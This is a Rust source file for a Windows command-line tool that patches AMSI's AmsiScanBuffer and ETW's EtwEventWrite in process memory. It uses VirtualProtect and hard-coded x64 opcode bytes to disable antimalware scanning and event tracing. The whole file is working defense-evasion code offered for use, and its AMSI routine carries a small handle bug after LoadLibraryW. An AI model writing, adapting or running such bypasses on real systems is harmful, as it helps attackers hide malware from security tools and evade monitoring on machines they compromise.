use std::env;
use std::ptr::copy_nonoverlapping;
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::Memory::*;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 2 {
        println!("Evasion & Bypass Module");
        println!("Usage: bypass <amsi|etw|all>");
        return;
    }

    match args[1].as_str() {
        "amsi" => bypass_amsi(),
        "etw" => bypass_etw(),
        "all" => {
            bypass_amsi();
            bypass_etw();
        }
        _ => println!("[!] Unknown option: {}", args[1]),
    }
}

fn bypass_amsi() {
    println!("[*] Attempting AMSI bypass...");
    unsafe {
        let amsi_dll = GetModuleHandleW(encode_utf16("amsi.dll").as_ptr());
        if amsi_dll == 0 {
            // Try loading it if not present
            let loaded = LoadLibraryW(encode_utf16("amsi.dll").as_ptr());
            if loaded == 0 {
                println!("[!] amsi.dll not found.");
                return;
            }
        }

        let amsi_scan_buffer = GetProcAddress(amsi_dll, b"AmsiScanBuffer\0".as_ptr());
        if amsi_scan_buffer.is_none() {
            println!("[!] AmsiScanBuffer not found.");
            return;
        }
        let addr = amsi_scan_buffer.unwrap() as *mut u8;

        // x64 patch: mov eax, 0x80070057 (E_INVALIDARG); ret
        let patch: [u8; 6] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3];

        if patch_memory(addr, &patch) {
            println!("[+] AMSI patched successfully!");
        } else {
            println!("[!] AMSI patch failed.");
        }
    }
}

fn bypass_etw() {
    println!("[*] Attempting ETW bypass...");
    unsafe {
        let ntdll = GetModuleHandleW(encode_utf16("ntdll.dll").as_ptr());
        if ntdll == 0 {
            println!("[!] ntdll.dll not found.");
            return;
        }

        let etw_event_write = GetProcAddress(ntdll, b"EtwEventWrite\0".as_ptr());
        if etw_event_write.is_none() {
            println!("[!] EtwEventWrite not found.");
            return;
        }
        let addr = etw_event_write.unwrap() as *mut u8;

        // x64 patch: xor rax, rax; ret
        let patch: [u8; 4] = [0x48, 0x33, 0xC0, 0xC3];

        if patch_memory(addr, &patch) {
            println!("[+] ETW patched successfully!");
        } else {
            println!("[!] ETW patch failed.");
        }
    }
}

unsafe fn patch_memory(address: *mut u8, patch: &[u8]) -> bool {
    let mut old_protect: PAGE_PROTECTION_FLAGS = 0;
    if VirtualProtect(address as *const _, patch.len(), PAGE_READWRITE, &mut old_protect) == 0 {
        return false;
    }

    copy_nonoverlapping(patch.as_ptr(), address, patch.len());

    let mut temp: PAGE_PROTECTION_FLAGS = 0;
    VirtualProtect(address as *const _, patch.len(), old_protect, &mut temp);
    true
}

fn encode_utf16(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}
